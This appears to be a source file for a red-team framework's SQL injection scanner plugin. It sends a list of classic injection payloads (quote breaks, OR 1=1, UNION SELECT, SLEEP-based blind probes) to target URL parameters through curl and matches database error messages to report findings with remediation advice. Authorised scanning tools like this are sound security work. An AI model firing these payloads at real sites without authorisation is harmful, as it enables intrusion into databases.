"""
redteam/plugins/sqli_scanner.py
SQL Injection Scanner Plugin.

Injects common SQLi payloads into URL parameters and checks for
database error patterns in the response. For deeper testing,
wraps sqlmap via ToolAdapterBridge.

MITRE ATT&CK: T1190 (Exploit Public-Facing Application)
"""

from __future__ import annotations

import logging
import os
import re
import time
import urllib.parse
from datetime import datetime, timezone
from typing import Dict, List

from redteam.models import (
    AttackResult,
    ExecutionOutcome,
    PluginCapability,
    PluginExecutionContext,
    RedTeamFinding,
)
from redteam.plugin_base import RedTeamPlugin

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# SQLi payloads and error signatures
# ---------------------------------------------------------------------------

SQLI_PAYLOADS: List[Dict[str, str]] = [
    {"id": "single_quote", "payload": "'", "desc": "Single quote injection"},
    {"id": "or_true", "payload": "' OR '1'='1", "desc": "OR-based bypass"},
    {"id": "union_select", "payload": "' UNION SELECT NULL--", "desc": "UNION injection"},
    {"id": "comment", "payload": "1; --", "desc": "Statement termination"},
    {"id": "time_based", "payload": "1' AND SLEEP(1)--", "desc": "Time-based blind"},
    {"id": "double_quote", "payload": '"', "desc": "Double quote injection"},
    {"id": "integer_overflow", "payload": "1 OR 1=1", "desc": "Integer-based OR"},
]

# Database error signatures (case-insensitive)
DB_ERROR_PATTERNS: List[Dict[str, str]] = [
    {"pattern": r"SQL syntax.*MySQL",                "db": "MySQL"},
    {"pattern": r"Warning.*mysql_",                  "db": "MySQL"},
    {"pattern": r"MySQLSyntaxErrorException",        "db": "MySQL"},
    {"pattern": r"valid MySQL result",               "db": "MySQL"},
    {"pattern": r"PostgreSQL.*ERROR",                "db": "PostgreSQL"},
    {"pattern": r"pg_query\(\)",                     "db": "PostgreSQL"},
    {"pattern": r"PSQLException",                    "db": "PostgreSQL"},
    {"pattern": r"Microsoft.*ODBC.*SQL Server",      "db": "MSSQL"},
    {"pattern": r"Unclosed quotation mark",          "db": "MSSQL"},
    {"pattern": r"SqlException",                     "db": "MSSQL"},
    {"pattern": r"ORA-\d{5}",                        "db": "Oracle"},
    {"pattern": r"oracle.*driver.*error",            "db": "Oracle"},
    {"pattern": r"SQLite3::SQLException",            "db": "SQLite"},
    {"pattern": r"SQLite\.Exception",                "db": "SQLite"},
    {"pattern": r"SQLITE_ERROR",                     "db": "SQLite"},
    {"pattern": r"unrecognized token",               "db": "SQLite"},
    {"pattern": r"SQLSTATE\[",                       "db": "Generic SQL"},
    {"pattern": r"syntax error at or near",          "db": "Generic SQL"},
    {"pattern": r"Syntax error.*in query expression", "db": "Generic SQL"},
]


class SQLiScannerPlugin(RedTeamPlugin):
    """SQL injection detection via error-based and pattern-matching analysis."""

    def name(self) -> str:
        return "sqli_scanner"

    def category(self) -> str:
        return "web"

    def mitre_ids(self) -> List[str]:
        return ["T1190"]

    def capabilities(self) -> PluginCapability:
        return PluginCapability(
            requires_network=True,
            requires_docker=False,
            safe_mode_supported=True,
            destructive=False,
            evidence_level="stdout",
            supports_scope_filtering=True,
            supports_timeout_override=True,
            default_timeout=90,
        )

    def run(self, context: PluginExecutionContext) -> AttackResult:
        """Inject SQL payloads and check for database error signatures."""
        t0 = time.time()
        target_url = context.base_url or f"http://{context.target_host}"
        findings: List[RedTeamFinding] = []
        all_raw_output: List[str] = []
        evidence_files: List[str] = []

        params = context.config.get("_test_params", ["id", "user", "page", "item", "cat"])

        for param in params:
            if context.cancel_event and context.cancel_event.is_set():
                break

            for payload_info in SQLI_PAYLOADS:
                if context.cancel_event and context.cancel_event.is_set():
                    break

                encoded_payload = urllib.parse.quote(payload_info["payload"], safe="")
                test_url = f"{target_url}?{param}={encoded_payload}"

                # Execute
                if context.tool_runner:
                    command = f'curl -s --max-time {context.timeout} "{test_url}"'
                    result = context.tool_runner.run_tool("curl", command, timeout=context.timeout)
                    response_body = result.raw_output
                else:
                    mock_responses = context.config.get("_mock_responses", {})
                    key = f"{param}_{payload_info['id']}"
                    response_body = mock_responses.get(key, "")

                if not response_body:
                    continue

                all_raw_output.append(
                    f"--- {param}={payload_info['id']} ---\n{response_body[:300]}"
                )

                # Check for database error patterns
                matches = self._check_errors(response_body)
                if matches:
                    db_type = matches[0]["db"]
                    findings.append(RedTeamFinding(
                        title=f"SQL Injection ({payload_info['desc']}) on '{param}' [{db_type}]",
                        severity="Critical",
                        finding_type="SQLi",
                        url=test_url,
                        parameter=param,
                        evidence_snippet=(
                            f"Database error detected ({db_type}) when injecting "
                            f"'{payload_info['payload']}'. "
                            f"Matched pattern: {matches[0]['pattern']}"
                        ),
                        mitre_ids=["T1190"],
                        remediation=(
                            "Use parameterized queries / prepared statements. "
                            "Never concatenate user input into SQL. "
                            "Apply input validation and WAF rules."
                        ),
                        confidence="CONFIRMED",
                    ))
                    # Skip remaining payloads for this param once SQLi confirmed
                    break

        # Write evidence
        if context.evidence_dir and all_raw_output:
            evidence_path = os.path.join(
                context.evidence_dir, f"sqli_scan_{context.target_host}.txt"
            )
            try:
                os.makedirs(context.evidence_dir, exist_ok=True)
                with open(evidence_path, "w", encoding="utf-8") as f:
                    f.write(f"# SQLi Scan: {target_url}\n")
                    f.write(f"# Timestamp: {datetime.now(timezone.utc).isoformat()}\n")
                    f.write(f"# Parameters: {', '.join(params)}\n")
                    f.write(f"# Payloads: {len(SQLI_PAYLOADS)}\n\n")
                    f.write("\n\n".join(all_raw_output))
                evidence_files.append(evidence_path)
                for finding in findings:
                    finding.evidence_path = evidence_path
            except OSError as e:
                logger.warning(f"[SQLiScanner] Could not write evidence: {e}")

        duration = round(time.time() - t0, 3)
        outcome = ExecutionOutcome.SUCCESS if findings else ExecutionOutcome.NO_SIGNAL

        return AttackResult(
            outcome=outcome,
            plugin_name=self.name(),
            target=target_url,
            findings=findings,
            raw_output="\n".join(all_raw_output[:5]),
            evidence_files=evidence_files,
            duration_sec=duration,
            started_at=datetime.fromtimestamp(t0, tz=timezone.utc).isoformat(),
            finished_at=datetime.now(timezone.utc).isoformat(),
        )

    # ------------------------------------------------------------------
    # Helpers
    # ------------------------------------------------------------------

    @staticmethod
    def _check_errors(response_body: str) -> List[Dict[str, str]]:
        """Check response for database error patterns."""
        matches = []
        for err in DB_ERROR_PATTERNS:
            if re.search(err["pattern"], response_body, re.IGNORECASE):
                matches.append(err)
        return matches
